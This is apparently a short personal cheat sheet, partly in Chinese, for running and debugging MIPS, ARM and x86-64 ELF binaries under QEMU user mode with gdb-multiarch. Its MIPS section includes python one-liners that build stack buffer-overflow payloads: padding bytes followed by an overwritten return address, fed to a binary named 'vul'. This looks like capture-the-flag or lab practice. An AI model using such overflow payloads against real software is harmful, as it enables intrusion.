# Mips
```
qemu
qemu-user-static
qemu-system
gdb
mips编译器
gdb-multiarch
wine


qemu-mipsel ./vul `python -c "print 'a'*28+'\x14\x08\x40\x00'"` 

动态编译qemu运行加L
-L /usr/mips-linux-gnu/

`python -c "print 'a'*48+'\x00\x00\x00\x00\x00\x51\07\x40'"`

$(python -c "print 'a'*48+'\x00\x00\x00\x00\x00\x51\07\x40'")
0x616161616161616161616161616161616161616161616161616161616161616161616161616161616161616161616161510740000000000000
aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa
```

# For Elf ARM aarch64 statically linked
```
sudo apt install qemu-user qemu-user-static
qemu-aarch64 -g 1234 ./nightfall_loader
gdb-multiarch ./nightfall_loader
```
# For Elf x86-64 dynamically linked
```
qemu-x86_64 -L / -g 31337 ./lbproc

qemu-x86_64   run an x86-64 Linux ELF under QEMU user mode
-L /          use your host / as the library/interpreter root
-g 31337      wait for GDB on TCP port 31337
./lbproc      target binary
```
